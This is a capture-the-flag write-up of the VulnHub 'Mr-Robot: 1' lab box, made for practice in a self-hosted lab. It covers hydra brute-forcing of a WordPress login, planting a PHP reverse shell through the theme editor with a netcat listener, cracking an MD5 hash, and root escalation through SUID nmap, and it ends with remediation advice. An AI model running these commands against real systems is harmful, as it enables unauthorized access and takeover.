# Mr. Robot

| Field | Value |
|-------|-------|
| **Source** | VulnHub |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Date Solved** | 2026-12-12 |
| **Techniques** | Enumeration, Brute Force, Reverse Shell, Privilege Escalation |
| **Tools** | nmap, hydra, netcat, [CrackStation](https://crackstation.net/) |

## Summary

*Mr. Robot (VulnHub "Mr-Robot: 1") is a beginner Linux box themed on the show, with three flags (key-1/2/3-of-3) to collect. Only HTTP/HTTPS are open, serving a WordPress site. robots.txt hands over the first key and a huge wordlist (fsocity.dic). I use that wordlist with hydra to enumerate a valid WordPress user (Elliot), then brute-force his password (ER28-0652), log into wp-admin, and plant a PHP reverse shell in a theme template to land a shell as the web user. In robot's home I find a world-readable password.md5, crack it, and su to robot for the second key. Finally, nmap carries the SUID bit, so its legacy interactive mode (!sh) drops a root shell and the third key.*

## Target & scope

- **Platform / source:** VulnHub — Mr-Robot: 1 (VirtualBox VM)
- **Target:** 192.168.56.107 (host-only network)
- **Exposed services:** HTTP 80, HTTPS 443 (SSH is closed)
- **Goal:** capture key-1-of-3, key-2-of-3, key-3-of-3
- **Authorization:** self-hosted lab VM on my own network

## Enumeration

```bash
sudo nmap -sS -sV -p- 192.168.56.107
```

Port 22 **closed**, 80 Apache httpd, 443 Apache ssl/http. The web app is the entire attack surface.

### robots.txt

```txt
User-agent: *
fsocity.dic
key-1-of-3.txt
```

`/key-1-of-3.txt` is the first flag, and `/fsocity.dic` is a wordlist (~858k lines, deduped to ~11k with `sort -u`).

## Findings

1. **WordPress user enumeration + weak password** — different login error messages leak valid usernames.
2. **Admin-panel RCE** — WordPress admin lets you edit theme PHP.
3. **World-readable password hash** — `/home/robot/password.md5` is readable, unsalted MD5 cracks instantly.
4. **SUID nmap** — nmap has the SUID bit; its legacy interactive mode runs shell commands as root.

## Exploitation

### 1. Enumerate a valid WordPress user (hydra)

```bash
hydra -L fsocity.dic -p test 192.168.56.107 http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:Invalid username" -f
# [80][http-post-form] login: Elliot   password: test
```

### 2. Brute-force Elliot's password

```bash
hydra -l Elliot -P fsocity.dic 192.168.56.107 http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:is incorrect" -f
# [80][http-post-form] login: Elliot   password: ER28-0652
```

### 3. WordPress admin → reverse shell

Edited the active theme's `404.php` with the [pentestmonkey PHP reverse shell](https://github.com/pentestmonkey/php-reverse-shell). Caught it with `nc -lvnp 4444`.

### 4. Crack password.md5 → su to robot

```txt
robot:c3fcd3d76192e4007dfb496cca67e13b
```

The hash is the MD5 of `abcdefghijklmnopqrstuvwxyz`. [CrackStation](https://crackstation.net/) returned it instantly.

```bash
su robot        # password: abcdefghijklmnopqrstuvwxyz
cat key-2-of-3.txt
```

## Privilege escalation — SUID nmap

```bash
find / -perm -4000 -type f 2>/dev/null
# /usr/local/bin/nmap
```

```bash
nmap --interactive
nmap> !sh
id
# uid=0(root) gid=0(root)
cat /root/key-3-of-3.txt
```

## Proof / flags

- **key-1-of-3.txt** — from robots.txt
- **key-2-of-3.txt** — robot's home, after su
- **key-3-of-3.txt** — `/root` after SUID-nmap root shell

## Remediation

- **Don't expose wordlists/flags via robots.txt — High.**
- **WordPress login hardening — High.** Enforce strong passwords, rate-limit brute force, return generic errors.
- **Disable the theme editor — High.** Set `DISALLOW_FILE_EDIT`.
- **Protect secrets — High.** Don't make password hashes world-readable; use bcrypt/argon2.
- **Remove SUID from nmap — Critical.** No interactive tool should be SUID root.

## Lessons & what I looked up

- **Reliance this box:** Hint used.
- **Biggest learnings:** (1) different login error messages leak valid usernames; (2) WordPress admin is effectively RCE via the theme editor; (3) always read world-readable files in other users' homes; (4) enumerate SUID binaries early.

> **SUID / [GTFOBins](https://gtfobins.github.io/) privesc** keeps recurring (nmap here; SUID `find` on DC-1).

---

Related: Playbook: Web App Recon & Credential Testing · Concept: Shells (Bind, Reverse & Listeners)
